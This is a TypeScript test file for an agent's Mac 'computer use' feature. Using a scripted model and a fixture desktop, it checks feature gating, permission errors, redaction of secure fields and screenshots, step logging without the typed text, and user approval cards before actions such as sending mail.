import { expect, test } from "bun:test";
import { mkdtemp, readdir, readFile, rm, stat } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ROOT } from "../../../../lib.ts";
import { Host } from "../../../../../apps/linux/src/host";
import { startServer } from "../../../../../apps/linux/src/server";

// Decision 0049, computer use C1–C3 (CU-01–14): an in-process Host, the scripted model and a synthetic bridge with a fixture desktop.
const screen = "/9j/4AAQSkZJRgABAQAASABIAAD/4QBMRXhpZgAATU0AKgAAAAgAAYdpAAQAAAABAAAAGgAAAAAAA6ABAAMAAAABAAEAAKACAAQAAAABAAAAQKADAAQAAAABAAAAKAAAAAD/wAARCAAoAEADASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9sAQwAJCQkJCQkQCQkQFhAQEBYeFhYWFh4mHh4eHh4mLiYmJiYmJi4uLi4uLi4uNzc3Nzc3QEBAQEBISEhISEhISEhI/9sAQwELDAwSERIfEREfSzMqM0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tL/90ABAAE/9oADAMBAAIRAxEAPwD3Csq41e3hbYgLkenSrV+StnIRwdtcTXiZpmE8O1CnuzuwuHjUvKR0P9u/9Mv1/wDrUf27/wBMv1/+tUT6KyRGTzAcLnGKw68yvjsdRsqrtf0OqnQoT+H9Tof7d/6Zfr/9aj+3f+mX6/8A1q56txNFZ4hJ5gGVzjFFDHY6tdUne3oFShQh8X6mhb6vbzNscFCfXpWrXn1dtYEtZxk8nbXp5XmE8Q3CpujlxWHjTtKJ/9D2TUP+PKT6VxVdvfKWtJFUZO2uIr5TPV+9j6HrYD4WSebKRtLNj0ya6WZLX7MxFsQdp52jjiuWrUfV7p4zGQuCMHj/AOvXFgsTTgpqq99tLm9enKTjymrClr9mUm2JO0c7RzxXNebKBtDNj0ya0E1e6SMRgLgDA4/+vWXRjcTTmoKk9t9LBQpyi5cwV2un/wDHlH9K4qu3sVK2kasMHbXbkS/ey9DDH/Cj/9H3Gsu40m1nbeuUJ9On5VqUVjWoU6q5akblwnKDvFmD/YSf89D+X/16P7CT/nofy/8Ar1vUVyf2Xhf5Pxf+Zt9aq/zGD/YSf89D+X/16P7CT/nofy/+vW9RR/ZeF/k/F/5h9aq/zGXb6TawNvbLkevT8q1KKK66NCnSXLTjYxnOU3eTP//Z";
const hostName = "Computer use fixture";
type Call = { name: string; arguments: Record<string, unknown> };
type Prompt = { id: string; prompt: string; options: string[] };
type Answer = string | { cancel: true } | undefined;
type Command = { type: "command"; id: string; op: string; [key: string]: unknown };
type Reply = { ok: boolean; data?: unknown; error?: string; message?: string } | "close" | undefined;
type Bridge = { commands: Command[]; messages: any[]; send(value: unknown): void; reply(command: Command, value: Exclude<Reply, "close" | undefined>): void; close(): Promise<void> };
type Chat = { id: number; script: string; results: string[]; prompts: Prompt[] };
type Fixture = { host: Host; data: string; origin: string; requests: any[]; localCookie: string;
  api(path: string, method?: string, body?: unknown): Promise<Response>; local(path: string, method?: string, body?: unknown): Promise<Response>;
  bridge(hello?: Record<string, unknown>, answer?: (command: Command) => Reply): Promise<Bridge>;
  chat(calls: Call[], options?: ChatOptions): Promise<Chat> };
type ChatOptions = { conversation?: number; answer?: (prompt: Prompt) => Answer | Promise<Answer>; waits?: Record<number, number> };

const ready = { type: "hello", version: 1, display: { width: 1440, height: 900 }, screen: true, accessibility: true, locked: false };
const plain = (content: unknown): string => typeof content === "string" ? content
  : Array.isArray(content) ? content.map(part => typeof part === "string" ? part : (part as { text?: string }).text ?? "").join("") : JSON.stringify(content ?? "");
const call = (name: string, args: Record<string, unknown> = {}): Call => ({ name: `ox_computer_${name}`, arguments: { purpose: `Computer ${name}`, ...args } });
const parsed = (text: string) => { try { return JSON.parse(text); } catch { return { error: text }; } };
const app = (name: string, bundleID: string, pid: number) => ({ name, bundleID, pid });
const notes = app("QA Notes", "com.openox.qa.notes", 101), mail = app("QA Mail", "com.openox.qa.mail", 102), vault = app("QA Vault", "com.openox.qa.vault", 103);
const finder = app("Finder", "com.apple.finder", 201), terminal = app("Terminal", "com.apple.Terminal", 202), settings = app("System Settings", "com.apple.systempreferences", 203),
  installer = app("Installer", "com.apple.installer", 204), openox = app("OpenOx", "com.openox.agent", 900);
const apps: Record<string, { app: ReturnType<typeof app>; window: string; elements: Record<string, unknown>[] }> = {
  "QA Notes": { app: notes, window: "Groceries", elements: [
    { id: "n1", role: "AXTextArea", label: "Note", value: "Eggs", x: 0.1, y: 0.15, width: 0.6, height: 0.6 },
    { id: "n2", role: "AXButton", label: "New note", enabled: false, x: 0.02, y: 0.05, width: 0.05, height: 0.03 }] },
  "QA Mail": { app: mail, window: "Re: Lunch", elements: [
    { id: "m1", role: "AXButton", label: "Send", x: 0.85, y: 0.05, width: 0.06, height: 0.04 },
    { id: "m2", role: "AXTextField", label: "To", value: "ada@example.com", x: 0.1, y: 0.1, width: 0.5, height: 0.03 },
    { id: "m3", role: "AXButton", label: "Archive", x: 0.75, y: 0.05, width: 0.06, height: 0.04 }] },
  "QA Vault": { app: vault, window: "Unlock", elements: [
    { id: "v1", role: "AXSecureTextField", label: "Master key", secure: true, value: "hunter2-stored", x: 0.3, y: 0.4, width: 0.4, height: 0.04 },
    { id: "v2", role: "AXTextField", label: "Verification code", value: "654321", x: 0.3, y: 0.5, width: 0.4, height: 0.04 },
    { id: "v3", role: "AXButton", label: "Unlock", x: 0.45, y: 0.6, width: 0.1, height: 0.04 }] },
  "QA Big": { app: app("QA Big", "com.openox.qa.big", 104), window: "Everything",
    elements: Array.from({ length: 200 }, (_, index) => ({ id: `b${index}`, role: "AXStaticText", label: `Row ${index}`, x: 0, y: index / 200, width: 1, height: 0.005 })) },
  "Finder": { app: finder, window: "Downloads", elements: [
    { id: "f1", role: "AXRow", label: "report.pdf", x: 0.2, y: 0.2, width: 0.5, height: 0.03 },
    { id: "f2", role: "AXMenuItem", label: "Move to Trash", x: 0.25, y: 0.3, width: 0.15, height: 0.02 },
    { id: "f3", role: "AXMenuItem", label: "移到废纸篓", x: 0.25, y: 0.33, width: 0.15, height: 0.02 }] },
  "Terminal": { app: terminal, window: "zsh", elements: [{ id: "t1", role: "AXTextArea", label: "Shell", x: 0, y: 0.05, width: 1, height: 0.9 }] },
  "System Settings": { app: settings, window: "Wi-Fi", elements: [{ id: "s1", role: "AXCheckBox", label: "Wi-Fi", value: "1", x: 0.6, y: 0.2, width: 0.05, height: 0.03 }] },
  "Installer": { app: installer, window: "Install QA Tool", elements: [{ id: "i1", role: "AXButton", label: "Continue", x: 0.8, y: 0.9, width: 0.1, height: 0.04 }] },
  "OpenOx": { app: openox, window: "Main chat", elements: [] },
};
const opens: Record<string, string> = { "Setup.pkg": "Installer" };

type Desktop = ((command: Command) => Reply) & { show(name: string): void; hold(on: boolean): void };

/** The fixture desktop: QA Notes in front; QA Vault opens with its secure field focused, like an unlock window; a click on the Dock (the bottom edge) brings QA Mail forward,
 * the Dock's Trash is its bottom-right corner, and a window of QA Vault shows at the left edge. Like the Mac app, it refuses a step checked against another app
 * (front_changed) unless it may bring that app back, a drag onto the Trash that wasn't approved, a drag that would end in another app's window, and a key that
 * types into a secure field. `show` brings another app forward; `hold` keeps it there. */
function desktop(): Desktop {
  let front = "QA Notes", focus: string | undefined, held = false;
  const handle = (command: Command): Reply => {
    if (command.op === "observe") {
      const current = apps[front]!;
      return { ok: true, data: { app: current.app, window: { title: current.window }, display: { width: 1440, height: 900 },
        elements: front === "QA Big" ? current.elements : current.elements.slice(0, Number(command.maxElements)), truncated: false, ...(command.screenshot ? { screenshot: screen } : {}) } };
    }
    if (command.op === "open_app") {
      const name = opens[String(command.app)] ?? Object.keys(apps).find(key => key === command.app || apps[key]!.app.bundleID === command.app);
      if (!name) return { ok: false, error: "not_found" };
      if (command.resolve === true) return { ok: true, data: { app: apps[name]!.app } };
      front = name;
      focus = name === "QA Vault" ? "v1" : undefined;
      return { ok: true, data: { app: apps[name]!.app } };
    }
    if (command.op === "act") {
      if (typeof command.pid === "number") {
        const wanted = Object.keys(apps).find(key => apps[key]!.app.pid === command.pid);
        if (command.activate === true && wanted && wanted !== front && !held) { front = wanted; focus = undefined; }
        if (apps[front]!.app.pid !== command.pid) return { ok: false, error: "front_changed", message: apps[front]!.app.name };
      }
      const current = apps[front]!;
      if (command.action === "drag" && Number(command.toX) >= 0.95 && Number(command.toY) >= 0.97 && command.trash !== true) return { ok: false, error: "trash" };
      if (command.action === "drag" && Number(command.toX) <= 0.05 && front !== "QA Vault") return { ok: false, error: "drop_other_app", message: "QA Vault" };
      if (typeof command.element === "string") focus = command.element;
      const typing = command.action === "type" || command.action === "press" && /^(?:(?:Shift\+)?[^+]|Space|ControlOrMeta\+v)$/.test(String(command.key));
      if (typing && command.element === undefined && current.elements.some(item => item.id === focus && item.secure)) return { ok: false, error: "secure_field" };
      if (command.action === "click" && typeof command.y === "number" && command.y >= 0.97) front = "QA Mail";
      return { ok: true, data: { app: apps[front]!.app, window: { title: apps[front]!.window } } };
    }
    return { ok: false, error: "failed", message: `Unknown op ${command.op}` };
  };
  return Object.assign(handle, { show: (name: string) => { front = name; focus = undefined; }, hold: (on: boolean) => { held = on; } });
}

async function until(check: () => boolean, what: string, timeout = 5_000) {
  for (const deadline = Date.now() + timeout; Date.now() < deadline; await Bun.sleep(20)) if (check()) return;
  throw new Error(`Timed out waiting for ${what}`);
}

async function stored(directory: string, needle: string): Promise<string[]> {
  const found: string[] = [];
  for (const entry of await readdir(directory, { withFileTypes: true, recursive: true })) {
    if (!entry.isFile()) continue;
    const path = join(entry.parentPath, entry.name);
    if ((await readFile(path).catch(() => Buffer.alloc(0))).includes(needle)) found.push(path);
  }
  return found;
}

async function fixture(options: { gate?: boolean; images?: boolean; on?: boolean; remote?: boolean; rich?: boolean }, work: (fixture: Fixture) => Promise<void>) {
  const rich = options.rich ? "1" : "0";
  const env: Record<string, string> = { OPENOX_COMPUTER_USE: options.gate === false ? "0" : "1", OPENOX_REMOTE_CONTROL: options.remote ? "1" : "0", OPENOX_LOCAL_HOST_ENTRY: "1",
    OPENOX_PERSONAL_AGENT: "1", OPENOX_MUSE_PARITY: "1", OPENOX_ASSISTANT_VOICE: rich, OPENOX_RICH_ANSWERS: rich,
    OPENOX_EVIDENCE_ONLY: "0", OPENOX_BROWSER_JOBS: "1", OPENOX_BROWSER_TRUST: "1", OPENOX_VERTEX_ADC: "0", OPENOX_MEDIA_URL: "http://local-media.invalid" };
  const prior = Object.fromEntries(Object.keys(env).map(key => [key, process.env[key]]));
  Object.assign(process.env, env);
  const native = globalThis.fetch;
  globalThis.fetch = Object.assign(async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = new URL(input instanceof Request ? input.url : String(input));
    if (url.hostname === "127.0.0.1") return native(input, init);
    if (url.hostname === "local-media.invalid") return new Response(null, { status: 503 });
    throw new Error(`Unplanned test request: ${url.href}`);
  }, { preconnect: native.preconnect });
  const data = await mkdtemp(join(tmpdir(), "ox-computer-use-"));
  const requests: any[] = [], bridges: Bridge[] = [];
  const model = Bun.serve({ hostname: "127.0.0.1", port: 0, async fetch(request) {
    if (new URL(request.url).pathname.endsWith("/models")) return Response.json({ data: [{ id: "fixture" }] });
    const body = await request.json() as { messages: { role: string; content: unknown }[] };
    requests.push(body);
    const index = body.messages.findLastIndex(message => message.role === "user" && plain(message.content).includes("SCRIPT:"));
    const script = JSON.parse(Buffer.from(/SCRIPT:([A-Za-z0-9+/=]+)/.exec(plain(body.messages[index]?.content))?.[1] ?? "", "base64").toString() || "{}") as
      { nonce?: string; calls?: Call[]; waits?: Record<string, number> };
    const results = body.messages.slice(index + 1).filter(message => message.role === "tool").map(message => plain(message.content));
    if (script.waits?.[results.length]) await Bun.sleep(script.waits[results.length]!);
    const next = script.calls?.[results.length];
    const delta = next ? { tool_calls: [{ index: 0, id: `call_${crypto.randomUUID()}`, type: "function", function: { name: next.name, arguments: JSON.stringify(next.arguments) } }] }
      : { content: `RESULT ${script.nonce} ${JSON.stringify(results)}` };
    const chunk = (value: object, finish: string | null) => `data: ${JSON.stringify({ id: "fixture", object: "chat.completion.chunk", created: 0, model: "fixture",
      choices: [{ index: 0, delta: value, finish_reason: finish }] })}\n\n`;
    return new Response(chunk({ role: "assistant", ...delta }, null) + chunk({}, next ? "tool_calls" : "stop") + "data: [DONE]\n\n", { headers: { "content-type": "text/event-stream" } });
  } });
  let host: Host | undefined, server: Awaited<ReturnType<typeof startServer>> | undefined;
  try {
    host = await Host.open({ data, hostID: hostName, version: "fixture", quiet: true });
    await host.updateSettings({ ...options.gate !== false && options.on !== false ? { computerUse: true } : {}, ...options.remote ? { remoteControl: true } : {} });
    server = await startServer(host, { hostname: "127.0.0.1", port: 0 });
    const opened = host, port = server.port, origin = `http://127.0.0.1:${port}`, { token } = await host.devices.add("Fixture reader", "cli");
    const api = (path: string, method = "GET", body?: unknown) => native(`${origin}${path}`, { method,
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" }, ...(body === undefined ? {} : { body: JSON.stringify(body) }) });
    host.localWorkspaceOrigin = origin;
    const entry = await native(`${origin}/api/local-workspace`, { method: "POST", headers: { origin, "content-type": "application/json" },
      body: JSON.stringify({ grant: host.devices.createWorkspaceGrant().grant, name: "Mac browser" }) });
    const localCookie = entry.headers.get("set-cookie")!.split(";")[0]!;
    const local = (path: string, method = "GET", body?: unknown) => native(`${origin}${path}`, { method,
      headers: { origin, cookie: localCookie, "content-type": "application/json" }, ...(body === undefined ? {} : { body: JSON.stringify(body) }) });
    await host.setCustomProvider({ name: "Fixture", baseUrl: `http://127.0.0.1:${model.port}/v1`, models: ["fixture"], images: options.images !== false });
    const bridge = async (hello: Record<string, unknown> = ready, answer: (command: Command) => Reply = desktop()) => {
      const { secret } = JSON.parse(await readFile(join(data, "computer-bridge.json"), "utf8")) as { secret: string };
      const socket = new WebSocket(`ws://127.0.0.1:${port}/api/computer/bridge`, { headers: { authorization: `Bearer ${secret}` } } as unknown as string[]);
      const commands: Command[] = [], messages: any[] = [];
      const send = (value: unknown) => socket.send(JSON.stringify(value));
      socket.addEventListener("message", event => {
        const message = JSON.parse(String(event.data)) as Command;
        messages.push(message);
        if (message.type !== "command") return;
        commands.push(message);
        const reply = answer(message);
        if (reply === "close") socket.close();
        else if (reply) send({ type: "result", id: message.id, ...reply });
      });
      await new Promise<void>((resolve, reject) => { socket.addEventListener("open", () => resolve()); socket.addEventListener("error", () => reject(new Error("bridge refused"))); });
      const made: Bridge = { commands, messages, send, reply: (command, value) => send({ type: "result", id: command.id, ...value }),
        close: () => new Promise(resolve => { if (socket.readyState === WebSocket.CLOSED) return resolve(); socket.addEventListener("close", () => resolve()); socket.close(); }) };
      bridges.push(made);
      send(hello);
      for (let tries = 0; tries < 80; tries++) {
        const state = opened.computer?.desktop;
        if (state?.bridge && state.screen === hello.screen && state.accessibility === hello.accessibility && state.locked === hello.locked) break;
        await Bun.sleep(25);
      }
      return made;
    };
    const chat = async (calls: Call[], chatOptions: ChatOptions = {}): Promise<Chat> => {
      const id = chatOptions.conversation ?? ((await (await api("/api/conversations", "POST", { model: { provider: "custom", modelId: "fixture" } })).json()) as { id: number }).id;
      const nonce = crypto.randomUUID().slice(0, 8), script = Buffer.from(JSON.stringify({ nonce, calls, ...chatOptions.waits ? { waits: chatOptions.waits } : {} })).toString("base64");
      expect((await api(`/api/conversations/${id}/messages`, "POST", { text: `SCRIPT:${script}`, requestId: crypto.randomUUID() })).status).toBe(202);
      const prompts: Prompt[] = [];
      for (const deadline = Date.now() + 30_000; Date.now() < deadline; await Bun.sleep(40)) {
        const view = await (await api(`/api/conversations/${id}`)).json() as { busy: boolean; error?: string | null; pendingPrompt?: Prompt; messages: { role: string; content: unknown }[] };
        const pending = view.pendingPrompt;
        if (pending && !prompts.some(item => item.id === pending.id)) {
          prompts.push(pending);
          if (!chatOptions.answer) throw new Error(`Unexpected card: ${pending.prompt}`);
          const answer = await chatOptions.answer(pending);
          if (answer !== undefined) expect((await api(`/api/conversations/${id}/respond`, "POST", { promptId: pending.id, ...typeof answer === "string" ? { answer } : answer })).status).toBe(200);
        } else if (!view.busy && !pending) {
          const reply = plain(view.messages.at(-1)?.content);
          if (reply.startsWith(`RESULT ${nonce} `)) return { id, script, results: JSON.parse(reply.slice(`RESULT ${nonce} `.length)) as string[], prompts };
          if (view.error) throw new Error(`The turn failed: ${view.error}`);
        }
      }
      throw new Error("The chat turn did not finish");
    };
    await work({ host, data, origin, requests, localCookie, api, local, bridge, chat });
  } finally {
    for (const item of bridges) await item.close().catch(() => {});
    server?.stop(true);
    await host?.close();
    model.stop(true);
    globalThis.fetch = native;
    for (const [key, value] of Object.entries(prior)) { if (value === undefined) delete process.env[key]; else process.env[key] = value; }
    await rm(data, { recursive: true, force: true });
  }
}

const computerTools = (body: any) => (body.tools as { function: { name: string } }[]).map(tool => tool.function.name).filter(name => name.startsWith("ox_computer_"));
const acts = (bridge: Bridge) => bridge.commands.filter(command => command.op === "act").map(({ type: _type, id: _id, op: _op, pid: _pid, activate: _activate, ...rest }) => rest);

test("Computer use CU-01 without the gate there are no computer tools, endpoints or bridge secret; with it only the three tools join and remote control stays off", async () => {
  let off: any[] = [];
  await fixture({ gate: false }, async ({ host, data, origin, requests, api, local, chat }) => {
    await chat([]);
    off = requests[0].tools;
    expect(computerTools(requests[0])).toEqual([]);
    expect(off.map(tool => tool.function.name)).toContain("ox_web_browser_interact");
    expect(host.computer).toBeNull();
    expect(await stat(join(data, "computer-bridge.json")).catch(() => null)).toBeNull();
    expect((await api("/api/computer")).status).toBe(404);
    for (const [path, method, body] of [["/api/computer/agent", "GET"], ["/api/computer/agent", "PUT", { enabled: true }], ["/api/computer/agent/apps", "GET"]] as const)
      expect((await local(path, method, body)).status).toBe(404);
    expect((await fetch(`${origin}/api/computer/bridge`, { headers: { upgrade: "websocket" } })).status).toBe(404);
    expect(((await (await api("/api/settings")).json()) as { features: Record<string, unknown> }).features).not.toHaveProperty("computerUse");
  });
  await fixture({}, async ({ host, data, requests, api, bridge, chat }) => {
    await chat([]);
    expect(computerTools(requests[0])).toEqual(["ox_computer_observe", "ox_computer_act", "ox_computer_open_app"]);
    expect((requests[0].tools as { function: { name: string } }[]).filter(tool => !tool.function.name.startsWith("ox_computer_"))).toEqual(off);
    expect((await stat(join(data, "computer-bridge.json"))).mode & 0o777).toBe(0o600);
    for (const [path, method, body] of [["/api/computer", "GET"], ["/api/computer/remote", "PUT", { enabled: true }], ["/api/computer/screen/stream", "GET"]] as const)
      expect((await api(path, method, body)).status).toBe(404);
    expect((await api("/api/computer/agent")).status).toBe(200);
    const features = ((await (await api("/api/settings")).json()) as { features: Record<string, unknown> }).features;
    expect(features).toMatchObject({ computerUse: true });
    expect(features).not.toHaveProperty("remoteControl");
    const mac = await bridge();
    expect(host.computer!.desktop).toMatchObject({ bridge: true, screen: true, accessibility: true, locked: false });
    expect(host.computer!.enabled).toBe(false);
    expect(mac.messages.filter(message => message.type === "agent")).toEqual([{ type: "agent", on: false }]);
  });
}, 60_000);

test("Computer use CU-02/03 without the Mac app the tools say OpenOx isn't running; a missing permission or a locked Mac is named and nothing reaches the bridge", async () => {
  await fixture({}, async ({ host, bridge, chat }) => {
    const steps = [call("observe"), call("act", { action: "click", target: { x: 0.5, y: 0.5 } }), call("open_app", { app: "QA Notes" })];
    for (const result of (await chat(steps)).results) expect(result).toContain(`OpenOx isn't running on ${hostName}.`);
    const mac = await bridge({ ...ready, screen: false, accessibility: false });
    const missing = await chat(steps);
    expect(missing.results[0]).toContain("Allow Screen Recording for OpenOx");
    for (const result of missing.results.slice(1)) expect(result).toContain("Allow Accessibility for OpenOx");
    mac.send({ ...ready, locked: true });
    for (let tries = 0; tries < 40 && !host.computer!.desktop.locked; tries++) await Bun.sleep(25);
    for (const result of (await chat(steps)).results) expect(result).toContain("The Mac is locked");
    expect(mac.commands).toEqual([]);
    await mac.close();

    // The bridge's own answers: a permission it lacks, a lost bridge in the middle of a step, and replies matched by ID.
    // A step also needs the app in front from an observe or open_app in this request.
    const lossy = await bridge(ready, command => command.op === "act" ? "close" : command.op === "open_app" ? desktop()(command) : { ok: false, error: "no_accessibility" });
    const failed = await chat([call("observe"), call("act", { action: "click", target: { x: 0.5, y: 0.5 } }), call("open_app", { app: "QA Notes" }),
      call("act", { action: "click", target: { x: 0.5, y: 0.5 } })]);
    expect(failed.results[0]).toContain("Allow Accessibility for OpenOx");
    expect(failed.results[1]).toContain(`The assistant doesn't know which app is in front on ${hostName}, so nothing was sent.`);
    expect(failed.results[3]).toContain("The computer bridge disconnected. The step may or may not have happened.");
    expect(lossy.commands.map(command => command.op)).toEqual(["observe", "open_app", "act"]);
    const quiet = await bridge(ready, () => undefined);
    const first = host.computer!.command("observe", { n: 1 }), second = host.computer!.command("observe", { n: 2 });
    for (let tries = 0; tries < 40 && quiet.commands.length < 2; tries++) await Bun.sleep(25);
    const [one, two] = quiet.commands;
    expect(typeof one!.id).toBe("string");
    expect(one!.id).not.toBe(two!.id);
    quiet.reply(two!, { ok: false, error: "element_gone", message: "Gone" });
    quiet.reply(one!, { ok: true, data: { n: 1 } });
    expect(await first).toEqual({ ok: true, data: { n: 1 } });
    expect(await second).toEqual({ ok: false, error: "element_gone", message: "Gone" });
    expect(await host.computer!.command("observe", {}, 100)).toEqual({ ok: false, error: "bridge", message: "The computer bridge didn't answer in time." });
    const pending = host.computer!.command("observe");
    await quiet.close();
    expect(await pending).toEqual({ ok: false, error: "bridge", message: "The computer bridge disconnected." });
  });
}, 60_000);

test("Computer use CU-04 observe returns the front app, window and a bounded outline; secure fields carry no value; the screenshot reaches the model only during its task and is never stored", async () => {
  await fixture({}, async ({ host, data, requests, bridge, chat }) => {
    const mac = await bridge();
    const first = await chat([call("observe"), call("open_app", { app: "QA Vault" }), call("observe", { screenshot: false }), call("open_app", { app: "QA Big" }), call("observe", { screenshot: false })]);
    const front = parsed(first.results[0]!);
    expect(front).toEqual({ observation: expect.stringMatching(/^observation-/), app: notes, window: { title: "Groceries" }, display: { width: 1440, height: 900 }, truncated: false, screenshot: "attached",
      elements: [{ id: "n1", role: "AXTextArea", label: "Note", value: "Eggs", x: 0.1, y: 0.15, width: 0.6, height: 0.6 },
        { id: "n2", role: "AXButton", label: "New note", enabled: false, x: 0.02, y: 0.05, width: 0.05, height: 0.03 }] });
    const secured = parsed(first.results[2]!);
    expect(secured).toMatchObject({ app: vault, screenshot: "not requested", truncated: false });
    expect(secured.elements.slice(0, 2)).toEqual([{ id: "v1", role: "AXSecureTextField", label: "Master key", secure: true, x: 0.3, y: 0.4, width: 0.4, height: 0.04 },
      { id: "v2", role: "AXTextField", label: "Verification code", x: 0.3, y: 0.5, width: 0.4, height: 0.04 }]);
    const big = parsed(first.results[4]!);
    expect(big.elements).toHaveLength(150);
    expect(big.truncated).toBe(true);
    expect(mac.commands.filter(command => command.op === "observe").map(({ screenshot, maxWidth, maxHeight, maxElements }) => ({ screenshot, maxWidth, maxHeight, maxElements })))
      .toEqual([true, false, false].map(screenshot => ({ screenshot, maxWidth: 1280, maxHeight: 800, maxElements: 150 })));
    // The image joins the observe result until the next observe or another app comes forward, and only in the turn that made it.
    const image = (body: unknown) => JSON.stringify(body).includes(`data:image/jpeg;base64,${screen}`);
    expect(requests.map(image)).toEqual([false, true, false, false, false, false]);
    await chat([call("open_app", { app: "QA Notes" }), call("observe")], { conversation: first.id });
    expect(image(requests.at(-1))).toBe(true);
    const later = requests.length;
    await chat([], { conversation: first.id });
    expect(requests.slice(later).some(image)).toBe(false);
    expect(JSON.stringify(requests)).not.toContain("hunter2-stored");
    expect(JSON.stringify(requests)).not.toContain("654321");
    await host.logs.flush();
    expect(await stored(data, first.script.slice(8, 32))).not.toEqual([]);
    for (const offset of [100, 500, 900, 1300]) expect(await stored(data, screen.slice(offset, offset + 24))).toEqual([]);
  });
}, 60_000);

test("Computer use CU-05/10 in a chat the user starts, opening QA Notes, clicking, typing and Return need no cards; the bridge gets exactly those steps, each logged with the app and chat but not the text", async () => {
  await fixture({ images: false }, async ({ host, api, bridge, chat }) => {
    const mac = await bridge();
    const run = await chat([call("open_app", { app: "QA Notes" }), call("observe"), call("act", { action: "click", target: { element: "n1" } }),
      call("act", { action: "type", text: "Buy milk" }), call("act", { action: "press", key: "Enter" })]);
    expect(run.prompts).toEqual([]);
    expect(parsed(run.results[0]!)).toEqual({ app: notes });
    expect(parsed(run.results[1]!).screenshot).toBe("not available: this chat's model doesn't accept images");
    for (const result of run.results.slice(2)) expect(parsed(result)).toEqual({ app: notes, window: { title: "Groceries" } });
    expect(mac.commands.map(({ type: _type, id: _id, ...rest }) => rest)).toEqual([
      { op: "open_app", app: "QA Notes" },
      { op: "observe", screenshot: false, maxWidth: 1280, maxHeight: 800, maxElements: 150 },
      { op: "act", action: "click", element: "n1", pid: notes.pid },
      { op: "act", action: "type", text: "Buy milk", pid: notes.pid },
      { op: "act", action: "press", key: "Enter", pid: notes.pid },
    ]);
    const lines = host.logs.snapshot().filter(row => row.category === "computer").map(row => row.message).filter(line => /^(open_app|observe|act) /.test(line));
    for (const line of lines) expect(line).toContain(` conversation=${run.id} app="QA Notes" bundle=com.openox.qa.notes`);
    expect(lines.map(line => line.replace(/ conversation=\S+ app="[^"]*" bundle=\S+/, ""))).toEqual(["open_app", "observe elements=2", "act action=click", "act action=type chars=8", "act action=press key=Enter"]);
    await host.logs.flush();
    const log = await readFile(join(host.paths.logs, "host.jsonl"), "utf8");
    expect(log).toContain(`act conversation=${run.id} app=\\"QA Notes\\" bundle=com.openox.qa.notes action=type chars=8`);
    expect(log).not.toContain("Buy milk");
    // CU-10: the agent panel's Activity reads the same steps, newest first, each naming the app and the chat.
    const title = ((await (await api(`/api/conversations/${run.id}`)).json()) as { summary: { title: string } }).summary.title;
    const activity = (await (await api("/api/computer/agent")).json()) as { actions: { conversation: number; chat: string; app: { name: string; bundleID: string } | null; action: string; at: string }[] };
    expect(activity.actions.map(({ at: _at, ...rest }) => rest)).toEqual(["press", "type", "click", "observe", "open_app"]
      .map(action => ({ conversation: run.id, chat: title, app: { name: "QA Notes", bundleID: "com.openox.qa.notes" }, action })));
    expect(JSON.stringify(activity)).not.toContain("Buy milk");
  });
}, 60_000);

test("Computer use CU-06 Send in QA Mail asks one card naming the app, by its label and by commits; Approve sends once, Deny sends nothing and I'll do it myself hands the step over", async () => {
  await fixture({}, async ({ host, api, bridge, chat }) => {
    const mac = await bridge();
    const answers = ["Deny", "Approve once", "I'll do it myself", "Done", "Deny", "Approve once"];
    const send = { action: "click", target: { element: "m1" } }, reply = { action: "click", target: { x: 0.5, y: 0.95 }, commits: "Send the reply to Ada" };
    const run = await chat([call("open_app", { app: "QA Mail" }), call("observe", { screenshot: false }), call("act", { action: "click", target: { element: "m3" } }),
      call("act", send), call("act", send), call("act", send), call("act", send), call("act", reply), call("observe", { screenshot: false }), call("act", reply), call("act", reply)],
      { answer: () => answers.shift()! });
    const options = ["Approve once", "I'll do it myself", "Deny"];
    expect(run.prompts.map(prompt => [prompt.prompt, prompt.options])).toEqual([
      ...Array(3).fill(["Confirm in QA Mail\n\nClick \"Send\"", options]),
      [`Your turn in QA Mail\n\nClick "Send": do this step yourself on ${hostName}, then choose Done.`, ["Done"]],
      ...Array(2).fill(["Confirm in QA Mail\n\nSend the reply to Ada", options]),
    ]);
    for (const index of [3, 9]) expect(run.results[index]).toContain("The user declined this step. Nothing was sent to QA Mail.");
    for (const index of [2, 4, 10]) expect(parsed(run.results[index]!)).toEqual({ app: mail, window: { title: "Re: Lunch" } });
    expect(parsed(run.results[5]!)).toEqual({ handedOff: true, app: mail, window: { title: "Re: Lunch" } });
    // The hand-over leaves the screen to the user, so the old element IDs and the app in front no longer count.
    expect(run.results[6]).toContain("isn't in this chat's latest observation");
    expect(run.results[7]).toContain(`The assistant doesn't know which app is in front on ${hostName}, so nothing was sent.`);
    expect(acts(mac)).toEqual([{ action: "click", element: "m3" }, { action: "click", element: "m1" }, { action: "click", x: 0.5, y: 0.95 }]);
    const lines = host.logs.snapshot().filter(row => row.category === "computer").map(row => row.message);
    const commits = lines.filter(line => line.startsWith("commit "));
    for (const line of commits) expect(line).toContain(`commit conversation=${run.id} app="QA Mail" bundle=com.openox.qa.mail answer=`);
    expect(commits.map(line => /answer="([^"]+)"$/.exec(line)?.[1])).toEqual(["Deny", "Approve once", "I'll do it myself", "Deny", "Approve once"]);
    expect(lines.filter(line => line.startsWith("handoff "))).toEqual([`handoff conversation=${run.id} app="QA Mail" bundle=com.openox.qa.mail reason=commit answer="Done"`]);
